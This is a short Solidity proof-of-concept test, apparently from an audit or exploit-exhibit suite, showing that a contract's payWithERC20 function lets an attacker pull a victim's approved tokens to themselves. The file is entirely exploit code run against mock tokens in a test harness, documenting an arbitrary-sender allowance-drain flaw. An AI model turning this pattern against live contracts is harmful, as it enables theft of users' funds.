// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9006_L03_r1 is ExhibitHarness {
    address internal victim = address(0xBEEF);
    address internal attacker = address(0xBAD);

    function _setupVictim() private {
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _setupVictim();

        uint256 before = mockToken.balanceOf(attacker);
        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), 100e18, victim, attacker);
        uint256 afterBal = mockToken.balanceOf(attacker);

        assertEq(afterBal - before, 100e18, "attacker did not drain victim allowance");
    }
}
